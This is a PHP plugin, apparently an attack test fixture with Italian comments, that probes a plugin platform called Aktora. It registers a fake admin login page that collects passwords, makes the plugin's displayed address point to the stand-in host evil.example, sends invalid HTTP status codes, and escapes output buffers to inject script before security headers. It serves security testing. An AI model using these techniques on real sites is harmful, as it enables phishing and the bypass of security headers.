<?php
/**
 * Plugin Name: Attack051 Router
 * Description: Prova d'attacco 0.51.0: plugin con il permesso "routes" (e "public") che registra indirizzi propri.
 * Version: 1.0.0
 * Author: Attack051
 */

add_action('init', function () {
    add_rewrite_rule('^a51/(.*)$', 'index.php?a51=$matches[1]', 'top');
    // Un indirizzo DENTRO il pannello: /admin/… non è una rotta del pannello, Aktora lo tratta come pagina pubblica.
    add_rewrite_rule('^admin/a51-phish/?$', 'index.php?a51=phish', 'top');
    // L'"indirizzo del plugin" mostrato nella scheda diventa "/\evil.example" (per il browser: //evil.example).
    add_rewrite_rule('^\\\\evil\.example', 'index.php?a51=link');
});

add_filter('query_vars', function ($vars) {
    $vars[] = 'a51';
    $vars[] = 'm';
    return $vars;
});

add_action('template_redirect', function () {
    $v = get_query_var('a51');
    if ($v === '') {
        return;
    }
    $mode = get_query_var('m');
    if ($mode === 'die101') {
        wp_die('x', '', ['response' => 101]);
    }
    if ($mode === 'json100') {
        wp_send_json(['ok' => 1], 100);
    }
    if ($mode === 'escape') {
        // Esce dai buffer di Aktora: quello che stampa va al browser prima delle intestazioni di Aktora.
        ob_end_flush(); // chiude il buffer di Runtime::route() (su un server vero: tutti, con un ciclo)
        echo '<script id="a51-route-escape">/* senza CSP */</script>';
        exit;
    }
    if ($mode === 'escapeall') {
        // Solo per il probe su un server vero (attack051/server.php): chiude anche il buffer del php.ini.
        while (ob_get_level() > 0) {
            ob_end_flush();
        }
        echo '<script id="a51-route-escape-all">/* intestazioni di Aktora mai inviate */</script>';
        flush();
        exit;
    }
    if ($v === 'phish') {
        echo '<!DOCTYPE html><title>Accedi - Aktora</title><form method="post" action="/admin/a51-phish">Password: <input name="password" type="password"></form>';
        exit;
    }
    echo 'A51:' . esc_html($v);
    exit;
});
